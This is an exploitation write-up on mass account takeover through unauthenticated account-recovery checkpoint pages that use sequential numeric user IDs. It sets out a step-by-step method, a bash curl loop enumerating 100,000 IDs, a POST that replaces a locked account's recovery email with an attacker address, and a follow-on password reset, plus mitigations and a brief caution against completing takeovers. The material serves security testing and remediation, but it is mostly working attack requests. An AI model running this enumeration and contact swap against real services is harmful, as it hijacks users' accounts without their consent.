# Account Takeover via Sequential IDOR on Unauthenticated Account Recovery Checkpoint Pages

## Overview

Locked-account checkpoint pages accessible w/o auth. Sequential numeric ID in URL. Certain lock states allow updating recovery email/phone w/o identity verification → enumerate IDs, update contact, complete password reset → mass ATO. ~4% of accounts vulnerable in sampled population.

## Indicators of Vulnerability

- Recovery/checkpoint URLs contain sequential numeric user ID
- Checkpoint pages load without valid session cookie
- Recovery pages offer contact update before identity verification
- Distinct lock states with different verification requirements — some allow contact update before verification
- Response body/pre-filled fields disclose existing phone numbers or emails for locked accounts
- No CSRF token or session requirement on contact-update POST within checkpoint flow

## Exploitation Methodology

1. **Identify checkpoint URL pattern.** Find locked-account verification page URL structure. Locate numeric user ID in path or query.
2. **Confirm unauthenticated access.** Request checkpoint without session cookies. 200 response with account-specific content confirms missing auth.
3. **Enumerate accounts at scale.** Iterate sequentially through user IDs. Record IDs returning checkpoint pages (not 404/redirect).
4. **Identify vulnerable lock states.** Sample distribution from 1M-account enumeration:
 - Captcha only (~0.1%) — no security impact
 - Verify via existing email/SMS (~0.2%) — not exploitable
 - **Update email then verify (~0.17%) — exploitable**: allows new email without prior identity verification
 - **Update phone then verify (~3.88%) — exploitable**: allows new phone; may disclose existing number
5. **Submit attacker-controlled contact.** POST new email/phone. No auth or CSRF required.
6. **Complete password reset.** Use standard reset flow with newly registered attacker contact.

## Example Requests and Responses

### Step 1 — Unauthenticated Checkpoint Access

```http
GET /accounts/checkpoint/1000042/checkpoint_logged_out_main/ HTTP/1.1
Host: target.example.com
# No Cookie header

HTTP/1.1 200 OK
Content-Type: text/html
<!-- Account recovery form with pre-filled username or phone hint -->
```

### Step 2 — Sequential IDOR Enumeration

```bash
for USER_ID in $(seq 1000000 1100000); do
  RESPONSE=$(curl -s -o /dev/null -w "%{http_code}" \
    "https://target.example.com/accounts/checkpoint/${USER_ID}/checkpoint_logged_out_main/")
  if [ "$RESPONSE" = "200" ]; then
    echo "Locked account found: $USER_ID"
  fi
done
```

### Step 3 — Update Recovery Contact

```http
POST /accounts/checkpoint/1000042/checkpoint_logged_out_main/ HTTP/1.1
Host: target.example.com
Content-Type: application/x-www-form-urlencoded

email=attacker%40attacker.example.com&action=update_email

HTTP/1.1 302 Found
Location: /accounts/checkpoint/1000042/checkpoint_logged_out_main/verify/
```

### Step 4 — Password Reset

```http
POST /accounts/password/reset/ HTTP/1.1
Host: target.example.com
Content-Type: application/x-www-form-urlencoded

email=attacker%40attacker.example.com
```

## Validation

- Confirm unauthenticated access: request checkpoint URLs without session → 200 with account-specific content
- Confirm contact update: POST new email/phone → server acknowledges without identity verification
- Confirm password reset: initiate with updated contact → reset token delivered to attacker — stop here; don't complete ATO on real accounts
- Measure scope: enumerate 100K IDs sample, record proportion of vulnerable lock states, multiply by total user count

## Key Takeaways

- Account recovery flows are high-value targets — weaker auth requirements than normal login, maximum impact
- Sequential numeric user IDs reduce enumeration cost to trivial scan
- Every lock state variant must enforce auth before profile mutation
- Contact update (email, phone) requires proof of access to existing contact or authenticated session before accepting new value
- Sample enumeration enables accurate impact estimation: sample 1M IDs, measure hit rate, multiply by total user count
- Mitigations: require authenticated session on all checkpoint pages accepting profile mutations; never allow contact change before identity verification
